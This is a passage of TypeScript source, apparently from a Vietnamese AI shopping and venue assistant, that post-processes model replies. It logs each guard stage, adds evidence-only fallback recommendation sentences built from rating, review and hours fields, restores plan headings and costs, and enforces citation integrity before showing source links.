    // names, plus the pre-gate prose — the one place a "0 rows" / "all cut" verdict can be checked.
    // Every guarded turn (B-phase, 2026-09-20): the RAW model text and the text after each guard
    // stage are the only way to attribute a cut to the guard that made it.
    if (process.env.AUDIT_USAGE_LOG_FILE) {
      try { appendFileSync(process.env.AUDIT_USAGE_LOG_FILE, JSON.stringify({ type: 'tappyai_audit_grounding', suppressed: gated.suppressed, known: [...places.map(p => p.name || ''), ...productRecords.map(r => r.title || '')], placeSearch: placeSearchStatus ?? null, raw: mainText.slice(0, 2000), afterMoney: guarded.text.slice(0, 2000), afterSpec: specGuarded.slice(0, 2000), afterPlaceGuard: clarifiedBase.slice(0, 2000), afterV1: clarified.slice(0, 2000), preGate: scaffoldStripped.slice(0, 2000), postGate: gated.text.slice(0, 2000) }) + '\n') } catch { /* audit only */ }
    }
    /**
     * G1b — EVIDENCE-ONLY FALLBACK (v2 only). When the guards have taken every body
     * sentence and the engine did make a Pick with a retrieved rating, one sentence
     * built from card fields replaces the empty body. Nothing here can be invented:
     * name, rating, review count and hours are the row values the card renders.
     * Never says "đang mở" — hours from a provider are a schedule, not a live state
     * (owner rule). Vietnamese by default; English only when the user's message is
     * confidently English (the language detector reads undiacriticked Vietnamese
     * as English, so `lang` alone is not enough).
     */
    const fallbackSentence = (name: string | null = pickName): string | null => {
      if (!guardV2 || !name) return null
      const rating = ratingsByEntity.get(name)?.[0]
      if (typeof rating !== 'number') return null
      const count = reviewCountsByEntity.get(name)?.[0]
      const hours = hoursByEntity.get(name)
      const confidentlyEnglish = lang === 'en'
        && /\b(find|me|the|near|nearby|quiet|restaurant|please|want|looking|recommend|show|best|good|where|for|with)\b/i.test(userText)
        && !/[àáảãạăằắẳẵặâầấẩẫậèéẻẽẹêềếểễệìíỉĩịòóỏõọôồốổỗộơờớởỡợùúủũụưừứửữựỳýỷỹỵđ]/i.test(userText)
      const ratingText = confidentlyEnglish
        ? `${rating}⭐${typeof count === 'number' ? ` (${count.toLocaleString('en-US')} Google Maps reviews)` : ''}`
        : `${rating}⭐${typeof count === 'number' ? ` (${count.toLocaleString('vi-VN')} đánh giá Google Maps)` : ''}`
      const hoursText = hours
        ? (confidentlyEnglish ? `; opening hours per Google Maps: ${hours}` : `; giờ mở cửa theo Google Maps: ${hours}`)
        : ''
      return confidentlyEnglish
        ? `I'd go with **${name}** — ${ratingText}${hoursText}.`
        : collector?.consultTurn ? `**Mình chọn: ${name}** — ${ratingText}${hoursText}.` : `Mình chọn **${name}** — ${ratingText}${hoursText}.`
    }
    const releasedPrefix = flushedSent
    // Same whitespace-tolerant alignment as the final send below (see `alignReleasedPrefix`).
    const releasedPrefixEnd = releasedPrefix ? alignReleasedPrefix(gated.text, releasedPrefix) : 0
    const bodyAfterGuards = releasedPrefixEnd === null ? gated.text : gated.text.slice(releasedPrefixEnd)
    const bodyLetters = (bodyAfterGuards.replace(/\[CTA_BUTTONS\][\s\S]*?\[\/CTA_BUTTONS\]/g, '').replace(/\[FOLLOWUPS\][^\n]*/g, '').match(/\p{L}/gu) ?? []).length
    /**
     * 🚨 A FOLLOW-UP ABOUT ONE VENUE MAY ONLY EVER BE ANSWERED ABOUT THAT VENUE. Measured P3
     * 2026-09-19: "chỗ đó có đặt trước được không?" referred to Hyan Spa; the model re-searched with
     * "Hyan Spa Quận 1 đặt trước booking", Serper returned ten unrelated spas, the body named none,
     * and the backstop put "Mình chọn **AN's spa**" at the top — wrong information, stated as the
     * answer. When the route resolved the user's reference to prior venues (`referenced`), a
     * server-authored pick sentence is allowed ONLY for a row that matches one of them; when no
     * row does, no sentence is written (the honest "không tìm thấy" is the model's — the refetch
     * block asks for it) and the skip is logged.
     */
    const referenced = (collector?.consultativeV1?.referenced ?? []).map(n => normalizeVN(n.trim().toLowerCase())).filter(Boolean)
    const subjectOnly = (candidate: string | null): string | null => {
      if (referenced.length === 0) return candidate
      const matchesSubject = (name: string) => isGrounded(normalizeVN(name.trim().toLowerCase()), referenced)
      if (candidate && matchesSubject(candidate)) return candidate
      const inRows = places.map(p => p.name || '').find(n => n && matchesSubject(n)) ?? null
      console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'consultative_v1_pick_backstop', step: inRows ? 'subject_row' : 'skipped_referenced', candidate: candidate ?? null, subject: inRows }))
      return inRows
    }
    // c40 F8 (28 Sep 2026): the venue the MODEL chose (modelPick.ts), when the guards cut its sentence,
    // is the one every server-authored pick sentence names — never the engine's pick in its place.
    // Phase 3C / D7 (CONSULT_BRIEF on): the model's choice is not restored over the engine's — the engine Pick is the one every
    // server-authored pick sentence names (`pickName` below).
    const modelPickRow = collector?.consultBrief === true ? null : modelPickName(mainText, places.map(p => p.name || '').filter(Boolean))
    const pickForFallback = modelPickRow && fallbackSentence(modelPickRow) ? modelPickRow : pickName
    // M7 (agent path): Luna owns the answer — the evidence-only pick sentence is a BACKSTOP for a pick the guards cut, never a second
    // "Mình chọn …" under a short reply that already states it (measured M6 route test: the pick appeared twice).
    const pickAlreadyStated = !!collector?.agentMode && !!pickForFallback && pickStillStated(bodyAfterGuards, pickForFallback)
    // N5 rest (30/10): on one brain no server-authored pick / "not found" sentence is added - the model wrote the answer (review 30/10).
    const g1bFallback = collector?.oneBrain !== true && bodyLetters < 40 && !pickAlreadyStated ? fallbackSentence(subjectOnly(pickForFallback)) : null
    if (g1bFallback) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'place_claim_fallback', v2: guardV2, body_letters: bodyLetters, emitted: true }))
    /**
     * Consultative V1 backstop — THE PICK MUST BE STATED (rule 1). Measured 2026-09-18 on the
     * CONSULTATIVE-40: with rows and an engine pick in hand the model still wrote "bạn ưu tiên cái
     * gì nhất — giá rẻ, hiệu năng hay pin?" (S2) and named nothing — a prompt rule does not stop
     * that. When the body names NO retrieved venue/product at all, the pick sentence is built from
     * card fields (the same evidence-only sentence G1b uses; for shopping, the decision card's
     * recommended entity) and placed at the top. The model's own text is not removed.
     */
    const v1PickBackstop = (() => {
      // The Agent chooses what to say: the code does not write a "Mình chọn **X** — 4.9⭐ (N đánh giá Google Maps)…" sentence on top of its answer.
      if (g1bFallback || !collector?.consultativeV1?.on || collector.agentMode || collector.oneBrain === true) return null
      const body = bodyAfterGuards.replace(/\[(?:CTA_BUTTONS|TAPPY_SHOPPING|TAPPY_PLACES|TAPPY_PLAN)\][\s\S]*?\[\/(?:CTA_BUTTONS|TAPPY_SHOPPING|TAPPY_PLACES|TAPPY_PLAN)\]/g, '').replace(/\[FOLLOWUPS\][^\n]*/g, '')
      const shopping = shoppingPickFromMarker(collector.shoppingMarker)
      const known = [...places.map(p => p.name || ''), ...(shopping ? [shopping.name] : [])]
        .map(n => normalizeVN(n.trim().toLowerCase())).filter(Boolean)
      if (known.length === 0) return null
      // A venue named only inside an ALTERNATIVE sentence ("Nếu muốn…", "Ngoài ra…", "Hoặc…") is
      // not a pick — measured GATE A rerun 2026-09-19 (T5b ×2, S5b): the guards cut the pick
      // sentence and the body kept "Nếu muốn chỗ ngoài trời hơn, **Công viên Tao Đàn**…" alone,
      // so the reply offered alternatives to a choice it never made. A plain (un-bolded) mention
      // still counts (measured E4: "Dollhouse bar HCMC" without bold got a redundant pick on top).
      const ALT = /^\s*(?:n[eế]u|ngo[àa]i ra|ho[ặa]c|c[òo]n|thay v[àa]o [dđ][óo]|if you|or\b|alternatively|otherwise)/iu
      const namesKnown = (s: string) => {
        const f = normalizeVN(s.toLowerCase())
        return known.some(n => n.length >= 4 && f.includes(n)) || [...s.matchAll(/\*\*([^*\n]{3,80})\*\*/g)].some(m => isGrounded(normalizeHeading(m[1]), known))
      }
      // THE MODEL'S PICK SURVIVES THE GUARDS (modelPick.ts; c40 F8, 28 Sep 2026). When the venue the
      // model chose is no longer named in a pick sentence, ITS evidence-only sentence goes back — never
      // the engine's pick in its place (measured: "Nhà Hàng Ngon" cut, "The Lủi - Quán Nhậu" shown).
      const modelPick = modelPickRow
      if (modelPick && !pickStillStated(body, modelPick)) {
        const restored = fallbackSentence(subjectOnly(modelPick))
        console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'consultative_v1_pick_backstop', step: restored ? 'model_pick_restored' : 'model_pick_no_evidence' }))
        if (restored) return { sentence: restored, kind: 'place' as const }
      }
      // Phase 3C / D7 (CONSULT_BRIEF on): the engine Pick must be STATED. If the guards (or the model) left it out of every pick sentence, its
      // evidence-only sentence is put back — the same `fallbackSentence` the model-pick restore used, now naming the engine's Pick.
      if (collector?.consultBrief === true && pickName && !pickStillStated(body, pickName)) {
        const restoredEngine = fallbackSentence(subjectOnly(pickName))
        console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'engine_pick_authoritative', step: restoredEngine ? 'engine_pick_restored' : 'engine_pick_no_evidence' }))
        if (restoredEngine) return { sentence: restoredEngine, kind: 'place' as const }
      }
      const sentences = sentenceSpans(body).map(([a, b]) => body.slice(a, b)).filter(s => s.trim())
      const hasPickSentence = sentences.some(s => namesKnown(s) && !ALT.test(s) && !ALT_SENTENCE.test(s))
      // Consult V2 (replay FOOD-3/ENT-3): a reply that already states "**Mình chọn: X**" has its pick — a
      // second, backstop pick made the turn show two.
      // The whole settled reply, not only the not-yet-released body: a pick sentence already streamed
      // (released prefix) is still THE pick (replay TRAVEL-1 t5: backstop "Parosand" + the model's "Meliá").
      if (hasPickSentence || (collector?.consultTurn && /\*\*Mình chọn:/.test(gated.text))) return null
      // PHIÊN LUNA: a Luna reply with real text and no pick is a deliberate decline ("chưa có điểm núi để chọn đúng") —
      // the server does not invent one over it (replay 30/09 low TRAVEL-2 t2: backstop "Mình chọn: La Siesta Premium Saigon"
      // on a mountain trip). The backstop stays for an empty body.
      if (consultLunaEnabled() && bodyLetters >= 40) {
        console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'consultative_v1_pick_backstop', step: 'luna_decline_kept' }))
        return null
      }
      const altOnly = sentences.some(s => namesKnown(s))
      if (altOnly) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'consultative_v1_pick_backstop', step: 'alternatives_only' }))
      // The engine's Pick, or — when derivePick made none (measured T8: five shortlisted hotels,
      // no pick) — the engine's #1, which V1 rule 8 already names as the default choice.
      const engineFirst = collector?.placesRecommendations?.[0]?.entity.identity.name ?? null
      const place = fallbackSentence(subjectOnly(pickName ?? engineFirst))
      // PHIÊN LUNA: a reject turn's backstop never re-offers a name the consultation already showed (replay 30/09 SHOP-1
      // t6: "không thích màu đen" → "Mình chọn **<the black Scout case>**" — Haiku's baseline had the same B).
      // Luna more/reject: no backstop pick at all — Luna's own pick stands, or its honest "nothing new" does (a backstop
      // added a second pick on SPA-1 / ENT-1 t5 and a declined one on SHOP-3 t6).
      if (consultLunaEnabled() && (collector?.consultTurn === 'more' || collector?.consultTurn === 'reject')) {
        console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'consultative_v1_pick_backstop', step: 'luna_more_reject_skipped' }))
        return null
      }
      if (consultLunaEnabled() && collector?.consultTurn === 'reject') {
        const f = (s: string) => s.normalize('NFC').toLowerCase().replace(/\s+/g, ' ')
        const shownKeys = (collector?.consultShown ?? []).map(f).filter(n => n.length >= 4)
        const offered = f(place ?? shopping?.sentence ?? '')
        if (offered && shownKeys.some(n => offered.includes(n))) {
          console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'consultative_v1_pick_backstop', step: 'luna_reject_skipped_shown' }))
          return null
        }
      }
      if (place) return { sentence: place, kind: 'place' as const }
      if (shopping) return { sentence: shopping.sentence, kind: 'shopping' as const }
      return null
    })()
    if (v1PickBackstop) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'consultative_v1_pick_backstop', kind: v1PickBackstop.kind, body_letters: bodyLetters }))
    /**
     * B4 (S7, 2026-09-20): a SHOPPING turn whose product lines were all cut and that has no
     * decision marker to fall back on (every candidate rejected by the validator) used to ship
     * "mình gợi ý:" and nothing. The honest sentence is the server's — no product, no price, no
     * name: what was searched found nothing the guards could keep, and what would help next.
     */
    const shoppingNoneBackstop = (() => {
      if (g1bFallback || v1PickBackstop || !collector?.consultativeV1?.on || collector.oneBrain === true) return null
      if (bodyLetters >= 40 || collector.shoppingMarker || places.length > 0) return null
      if (productRecords.length === 0 && productQueries.length === 0) return null
      console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'consultative_v1_pick_backstop', kind: 'shopping_none', body_letters: bodyLetters, records: productRecords.length }))
      return lang === 'en'
        ? 'I could not find a listing in the results that matches this request closely enough to recommend — tell me the brand or the budget and I will search again.'
        : 'Mình chưa tìm được listing nào trong kết quả đủ khớp để gợi ý — bạn cho mình biết hãng hoặc tầm giá, mình tìm lại ngay.'
    })()
    const fallback = g1bFallback ?? v1PickBackstop?.sentence ?? shoppingNoneBackstop
    // The sentence goes where the body was — BEFORE the first structured block. Appending
    // it after [CTA_BUTTONS]/[FOLLOWUPS] put it below the buttons (measured on the
    // 2026-09-17 replay, run 2 #11), where the client renders it as an orphan line.
    // No literal "**" (UAT 2026-09-28): the model's settled prose — every sentence-cutting guard has
    // run — has unmatched bold dropped per line and markdown stripped from the string values of its
    // [TAPPY_PLAN] / [CTA_BUTTONS] / [FOLLOWUPS] blocks (`normalizeReplyMarkdown`). Done HERE, before
    // `prose` / `finalText` are composed, so the detectors still read exactly what ships.
    // Consult V2: the "Mình còn N lựa chọn nữa" line is re-placed HERE, after every sentence guard (replay
    // FOOD-1: added above, then cut by the V1 prose-shape cap).
    // …and a detailed plan gets back the heading lines a guard cut with the sentence under them.
    const groundedProse = ((t: string) => {
      // R9: the model's step commentary ("Đang tìm…", "Bây giờ mình sẽ lập…") never reaches the user.
      const narrated = collector?.consultTurn ? stripStepNarration(t) : { text: t, removed: 0 }
      if (narrated.removed) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'step_narration', removed: narrated.removed }))
      const restored = collector?.consultTurn === 'plan' ? restorePlanHeadings(mainText, narrated.text) : narrated.text
      // The cost line is about the venue the PLAN chose ("**Mình chọn: X**"), never simply the first search row —
      // replay FOOD-1 (30/09, level A): the plan for MANMARU priced "FEN Izakaya: 2 người × 100.000đ–600.000đ".
      const planCost = planCostSubject(restored, collector?.consultPick ?? collector?.placesRecommendations?.[0]?.entity.identity.name ?? null, priceBandsByEntity, [...consultCandidates, ...latestPlaces.map(p => p.name ?? '')])
      // …and its cost section shows code-written arithmetic (the chosen row's band, else the user's own
      // per-person budget) when the model's own numbers did not survive the guards.
      const restoredBudget = collector?.consultTurn === 'plan' && adviceEnabled() ? dropEmptyModelBudget(restored) : restored
      const headedCost = collector?.consultTurn === 'plan'
        ? appendConsultPlanCost(restoredBudget, {
          people: partyCount(collector.consultKnown?.so_nguoi),
          band: planCost.band,
          // The history is trimmed to 3 turns, so the per-person budget stated earlier comes from the router's slot.
          perHead: perPersonBudget([...(collector.consultKnown?.ngan_sach ? [collector.consultKnown.ngan_sach] : []), ...(collector.userTexts ?? [userText])]),
          unitPrice: collector.consultPlanPrice ?? null,
          pickName: planCost.name,
          lang,
        }).text
        : restored
      // A4 (02/10): a TRIP plan with no sourced prices still carries a budget — an estimated range by category, labelled as such.
      const headed = collector?.consultTurn === 'plan' && adviceEnabled() ? applyTripBudgetEstimate(headedCost, { lang, fallbackPeople: partyCount(collector.consultKnown?.so_nguoi) }).text : headedCost
      // …and no section of the plan is left as a bare heading (Luna 30/09 §7 c).
      // (owner 30/09: a section with no data is HIDDEN, and a requested stage the plan has no place for is said once, at the end)
      const emptyFilled = (() => {
        if (collector?.consultTurn !== 'plan') return { text: headed, filled: [] as string[] }
        const h = hideEmptyPlanSections(headed)
        // A trip plan is not an evening out: "lập kế hoạch đi chơi Đà Nẵng" asked for no karaoke / bar stage (02/10, A4).
        const gap = /"type"\s*:\s*"trip"/.test(h.text) ? null : missingStagesLine(h.text, collector.userTexts ?? [userText], lang)
        if (!gap) return { text: h.text, filled: h.hidden }
        const lines = h.text.split('\n')
        const at = lines.findIndex(l => /^\s*\[(?:FOLLOWUPS|CTA_BUTTONS|TAPPY_[A-Z_]+)\]/.test(l))
        const body = at < 0 ? `${h.text.replace(/\s+$/, '')}\n\n${gap}` : [...lines.slice(0, at), gap, '', ...lines.slice(at)].join('\n')
        return { text: body, filled: [...h.hidden, 'missing_stage'] }
      })()
      if (emptyFilled.filled.length) console.log(JSON.stringify({ type: 'tappyai_plan_empty_sections', hidden: emptyFilled.filled }))
      const withLineBase = consultRemainingLineN(emptyFilled.text, footerRemaining(placesView), lang, { add: !!collector?.consultButtons?.length && !styleLuna6On() })
      // A5 (02/10): a pick/more/reject that came back without tips / a next step gets the curated GENERAL ones (adviceFloor.ts).
      const advised = adviceEnabled() && collector?.consultTurn && adviceApplies(collector.consultDomain, collector.consultDomain === 'flight') ? ensureAdviceFloor(withLineBase, { domain: collector.consultDomain, turn: collector.consultTurn, known: collector.consultKnown, lang }) : { text: withLineBase, added: [] as string[] }
      if (advised.added.length) console.log(JSON.stringify({ type: 'tappyai_advice_floor', turn: collector?.consultTurn, domain: collector?.consultDomain, added: advised.added }))
      const withLine = advised.text
      // Safety net (replay 29/09): the guards can leave a consult reply with NO words (a compare whose every
      // sentence lacked evidence) — the user then sees only buttons. One honest sentence is put back.
      const proseOnly = withLine.replace(/\[(FOLLOWUPS|CTA_BUTTONS|TAPPY_[A-Z_]+)\][\s\S]*?\[\/\1\]/g, '')
      const emptyReply = !!collector?.consultTurn && !/[\p{L}\p{N}]/u.test(proseOnly)
      // CONSULT_FINAL_SYNTHESIS (Wave 2, default OFF = `neutralGap` is always false and nothing changes): an answer with NO words that is not a places/shopping consult turn - a turn
      // without a consult frame (it used to ship EMPTY), or a consult turn without a domain (it used to get the card-and-opening-hours sentence above) - gets one honest sentence that
      // says plainly the evidence was not enough, in no place/shopping vocabulary.
      const neutralGap = consultFinalSynthesisOn() && !/[\p{L}\p{N}]/u.test(proseOnly) && (!collector?.consultTurn || !collector?.consultDomain)
      const refs = collector?.consultRefers ?? []
      const honest = lang === 'en'
        ? 'I don\'t have checked details to answer this yet — open each card for rating, hours and price, or tap "See more".'
        : evidenceGapLine('vi', refs.length >= 2 ? refs.slice(0, 2).join(' và ') : null) ?? (refs.length >= 2
          ? `Mình chưa có đủ dữ liệu đã kiểm để so sánh ${refs.slice(0, 2).join(' và ')} — bạn mở từng thẻ để xem điểm, giờ mở và giá, hoặc bấm "Xem thêm".`
          : 'Mình chưa có đủ dữ liệu đã kiểm để trả lời câu này — bạn mở thẻ để xem điểm, giờ mở và giá, hoặc bấm "Xem thêm".')
      const neutralLine = lang === 'en'
        ? 'I searched but did not find enough reliable evidence to answer this fully. Tell me more precisely what you need (the year, the source or the aspect) and I will search again.'
        : 'Mình đã tìm nhưng chưa có đủ bằng chứng đáng tin để trả lời đầy đủ câu này. Bạn thử nói rõ hơn phạm vi (năm, nguồn hoặc khía cạnh cần biết) để mình tìm lại nhé.'
      const final = neutralGap ? `${neutralLine}\n\n${withLine.replace(/^\s+/, '')}`.trimEnd() : emptyReply ? `${honest}\n\n${withLine.replace(/^\s+/, '')}` : withLine
      if (neutralGap) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'empty_reply_neutral', consult_turn: collector?.consultTurn ?? null }))
      if (collector?.consultTurn) {
        const patches = [...consultPatches]
        if (narrated.removed) patches.push('step_narration')
        if (restored !== narrated.text) {
          patches.push('plan_headings')
          // Which headings, and how they looked in the model's text vs. what reached this point (diagnosis).
          const lost = mainText.split('\n').filter(l => /^\s*(?:#{1,4}\s*)?\*\*[^*\n]{2,60}\*\*\s*:?\s*$/.test(l) && !narrated.text.includes(l.trim())).slice(0, 6)
          console.log(JSON.stringify({ type: 'tappyai_plan_heading_loss', lost, sample: narrated.text.slice(0, 600) }))
        }
        if (headed !== restored) patches.push('plan_cost')
        if (emptyFilled.filled.length) patches.push('plan_empty_sections')
        if (/Mình còn \d+ lựa chọn/.test(final) && !/Mình còn \d+ lựa chọn/.test(mainText)) patches.push('remaining_line')
        if (neutralGap) patches.push('empty_reply_neutral')
        else if (emptyReply) patches.push('empty_reply_fallback')
        console.log(JSON.stringify({ type: 'tappyai_consult_patch', turn: collector.consultTurn, patches }))
      }
      // Phase 8 M3 citations (TAPPY_AGENT=2 only): [S#] markers → links to the pages the agent read this turn; nothing cited → one
      // sources line. Here, inside the grounded prose, so the TikTok fold and the grounding detector downstream see the final text.
      // WS2 final (Bug 2): on agent turns (buffered — nothing has been released yet) a list marker a guard left without its item goes.
      const bare0 = collector?.agentMode ? dropBareListMarkers(final) : { text: final, removed: 0 }
      if (bare0.removed) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'bare_list_marker', removed: bare0.removed }))
      // CONSULT_V3: a numbered list that lost an item is numbered 1, 2, 3 … again (listNumbering.ts).
      const renum = collector?.consultV3 === true ? renumberOrderedLists(bare0.text) : null
      if (renum?.renumbered) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'list_renumbered', lists: renum.renumbered }))
      const bare = renum ? { ...bare0, text: renum.text } : bare0
      // POST-UAT B3: a lead-in whose items a guard removed ("…như sau:" with nothing after it) goes too (agent turns only).
      const listed = collector?.agentMode ? dropOrphanLeadIns(bare.text) : bare
      if (listed.removed) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'orphan_lead_in', removed: listed.removed }))
      // CONSULTATIVE_IN_AGENT: the guards cut EVERY figure the draft stated → one honest sentence instead of silence (the citation step below adds the source).
      // (Not when a product / place card carries the prices: "chưa xác minh số này" next to a card full of prices contradicts it — live 2026-10-11, kettle.)
      const figLine = collector?.consultative && !collector.consultV3 && collector.agentMode && !collector.consultTurn && !collector.shoppingMarker && !collector.placesRecommendations?.length ? withUnverifiedFigureLine(mainText, listed.text, lang) : { text: listed.text, added: false }
      if (figLine.added) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'unverified_figure_line' }))
      if (!collector?.citationSources?.length) {
        // No page was read: the forced sentence still gets its source buttons — the search results the tool returned (held, never shown otherwise).
        if (figLine.added && collector?.unverifiedSources?.length) {
          const held = collector.unverifiedSources.filter(s => !/(?:^|\.)shopee\./i.test(s.host))
          return citeSources(figLine.text, held, allowedUrls, lang)
        }
        // Round 32 (CONSULTATIVE_IN_AGENT): no page was read, but a figure the reply states may be one a SEARCH RESULT states: that result's own link, labelled as such.
        if (collector?.consultative === true && collector.agentMode && !collector.shoppingMarker && !collector.placesRecommendations?.length) {
          const plan = planPriceSources(figLine.text, [], searchRows)
          if (plan.figures.length && plan.searchRows.length) {
            console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'price_source', pages: 0, search_results: plan.searchRows.length, figures: plan.figures.length, unmatched: plan.unmatched.length }))
            return citeSourcesDetailed(figLine.text, [], allowedUrls, lang, { fallback: [], searchLinks: plan.searchRows.map((r, i) => ({ id: `P${i + 1}`, host: r.host, url: r.url })) }).text
          }
        }
        return figLine.text
      }
      // WS2 citation integrity, step 2: no orphan / duplicate marker reaches the link step.
      const integrity0 = enforceCitationIntegrity(figLine.text)
      if (integrity0.removed) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'citation_integrity', removed: integrity0.removed }))
      // CONSULTATIVE_IN_AGENT: a Shopee page the agent read is not offered as a source button — opened without a login it is a "Login Required" page
      // (checked 2026-10-11 in a browser with no session). The facts it gave were still read; only the button is dropped.
      const buttonSources0 = collector.consultative ? collector.citationSources.filter(s => !/(?:^|\.)shopee\./i.test(s.host) && !/^https?:\/\/(?:[^/]*\.)?shopee\./i.test(s.url)) : collector.citationSources
      // CONSULT_V3 (UAT 17/10, citationSupport.ts): a marker stays only where its page's passages hold the sentence's distinctive tokens; when the
      // reply cited anything, only the sources still cited may become buttons (no "Nguồn:" fallback bringing an unsupported page back).
      const support = collector.consultV3 === true
        ? checkCitationSupport(integrity0.text, buttonSources0.map(s => ({ id: s.id, passages: collector.guardEvidence?.sources?.find(g => g.id === s.id)?.passages ?? [] })))
        : null
      if (support?.dropped.length) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'citation_support', dropped: support.dropped }))
      const integrity = support ? { ...integrity0, text: support.text } : integrity0
      const buttonSources = support?.hadMarkers ? buttonSources0.filter(s => support.keepIds.has(s.id)) : buttonSources0
      // Round 32 (CONSULTATIVE_IN_AGENT, price ↔ source): when no marker survives, the "Nguồn:" line names only the pages whose own passages state a figure of the
      // reply, and a figure only a search result states gets that result's link ("Giá theo kết quả tìm kiếm của …"). Live 2026-10-12: two snippet prices, source
      // button = the page that stated neither. A figure nothing states gets no source (the guards above decide the sentence; a source is never invented for it).
      if (collector.consultative === true && collector.agentMode) {
        const ev = collector.guardEvidence?.sources ?? []
        const pages = buttonSources.map(s => ({ ...s, passages: ev.find(g => g.id === s.id)?.passages ?? [] }))
        const plan = planPriceSources(integrity.text, pages, searchRows)
        if (plan.figures.length) {
          const cited = citeSourcesDetailed(integrity.text, buttonSources, allowedUrls, lang, { fallback: plan.pageSources, searchLinks: plan.searchRows.map((r, i) => ({ id: `P${i + 1}`, host: r.host, url: r.url })) })
          if (!cited.used) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'price_source', pages: plan.pageSources.length, search_results: plan.searchRows.length, figures: plan.figures.length, unmatched: plan.unmatched.length }))
          return cited.text
        }
      }
      return citeSources(integrity.text, buttonSources, allowedUrls, lang)
    })(settleMarkdown((() => {
      if (!fallback) return gated.text
      // V1 backstop: the pick is the FIRST sentence of the body; the model's text follows. The same
      // when G1b restores the MODEL's own pick (c40 F8): a restored pick below "Nếu muốn, …" reads
      // as an afterthought.
      const restoresModelPick = !!g1bFallback && !!modelPickRow && pickForFallback === modelPickRow && !pickStillStated(bodyAfterGuards, modelPickRow)
      if (((v1PickBackstop || shoppingNoneBackstop) && !g1bFallback) || restoresModelPick) {
        // The head is the SETTLED bytes of the released region (whitespace-normalised), so the
        // final send's alignment against the released prefix still holds.
        const head = releasedPrefixEnd === null ? '' : gated.text.slice(0, releasedPrefixEnd)
        return `${head}${fallback}\n\n${bodyAfterGuards.replace(/^\s+/, '')}`
      }
      const at = earliestMarker(gated.text)
      const head = gated.text.slice(0, at).replace(/\s+$/, '')
      const tail = gated.text.slice(at)
      return `${head}${head ? '\n\n' : ''}${fallback}${tail ? `\n\n${tail}` : ''}`
    })()))
    /**
     * The batch-level TikTok link, appended once at the very end of the reply.
     *
     * Deliberately OUTSIDE any place block, and under wording that says "related video": the TikTok
     * search is ONE query for the whole batch, so nothing establishes which restaurant a result is
     * about. It used to be attached to `results[0]` and captioned "Review TikTok" inside that
     * restaurant's card — measured on production, the video was about somewhere else entirely.
     *
     * 🔑 Folded in BEFORE the detector below, not after the enqueue. The reply the grounding
     * detector reads must be byte-identical to the reply the user gets; appending afterwards would
     * have made the detector analyse a different string than the one that shipped.
     */
    // 🚨 THE CARD CARRIES THE REVIEW LINK WHEN IT RENDERS, so the batch line is
    // dropped at its source rather than in the fold below — that keeps the fold
    // expression, and the ordering contract asserted on it, exactly as it was.
    const batchTikTok = cardOwnsEnrichment ? undefined : collector?.batchTikTokUrl
    // Phase 9: the app-owned shopping DECISION marker is folded into the SAME
    // string the detector analyses and the client receives — part of `finalText`,
    // never appended afterwards — so "detector in == user out" holds (the TikTok
    // line obeys the same rule). It carries only grounded synthesis data
    // (config/seller/price/url), has no prose or bold names for the grounding
    // detector to trip on, and — being in the message text — persists so the
    // decision survives reload (a tool-result field does not). Client parses +
    // strips it; see parseShoppingMarker.
    const markerSuffix = collector?.shoppingMarker ? `\n\n${collector.shoppingMarker}` : ''
    /**
     * The unified `[TAPPY_PLACES]` block, folded into `finalText` on exactly the
     * same terms as the shopping marker above — part of the string the detectors
     * read and the user receives, never appended afterwards.
     *
     * 🚨 EMISSION IS FLAG-GATED OFF. Two independent blockers, both recorded in
     * `config/product.ts`: Android and iOS cannot strip a marker they have never
     * been told about (shared fixture contract, rule 6), and a marker is
     * permanent storage, which Google Places terms forbid for Places content.
     * The recommendations are still BUILT on every turn — the data layer is
     * exercised and tested — they are simply not written into the reply.
     *
     * Built here rather than at tool time because photos resolve late, inside
     * this filter: serializing earlier would persist a block with no images.
     *
     * 🚨 DECLARED BELOW, NOT HERE. It needs `prose`, because a place earns a card
     * only if this reply already named it — see `recommendationsGroundedInProse`.
     */

    /**
     * Server-authored CTA. The model's own block is stripped FIRST — a prompt
     * rule is not a guarantee, and the client's parser takes the first match, so
     * leaving both would make the button set depend on ordering.
     *
     * 🚨 Also flag-gated off: the prompt still instructs the model to emit its
     * own block, and deleting that instruction is what must ship alongside this.
     * Until then the shipped behaviour is untouched.
     */
    const serverCta = (SERVER_AUTHORED_CTA && collector?.placesRecommendations?.length)
      ? renderCtaBlock(collector.placesRecommendations, lang)
      : ''
    const prose = (groundedProse && batchTikTok && isValidTikTokContentUrl(batchTikTok))
      ? `${groundedProse}\n\n🎵 [${escapeMarkdownLabel(relatedVideoLabel(lang))}](${sanitizeUrlForMarkdown(batchTikTok)})`
      : groundedProse
    // `finalText` keeps carrying the marker whether or not it was already sent.
    // It is not only what ships — it is what the money/spec/grounding detectors
    // read and what presentedNames/presentedIds are resolved against, so the
    // early send must not change it. Splitting delivery is allowed to change
    // WHEN the user sees the decision; it is not allowed to change what the
    // guards analysed or which candidates the turn recorded as presented.
    // The places block rides the SAME channel as the shopping decision, for the same reason: text
    // is the only thing that survives reload, so a structured card must live in the message. It is
    // therefore part of `finalText` too — the detectors read exactly what the user receives, and
    // "detector in == user out" still holds with two markers as it did with one.
    //
    // It cannot widen what the turn counts as presented: `recommendationsGroundedInProse` keeps
    // only places the prose ALREADY names (it drops any place `findPlaceOffset` cannot locate in
    // the prose), so every name the block carries is a name `seenIn` would have matched from the
    // prose alone. An empty grounded set emits no block at all, rather than an empty one.
    //
    // Appended after the shopping suffix so the existing marker order is untouched.
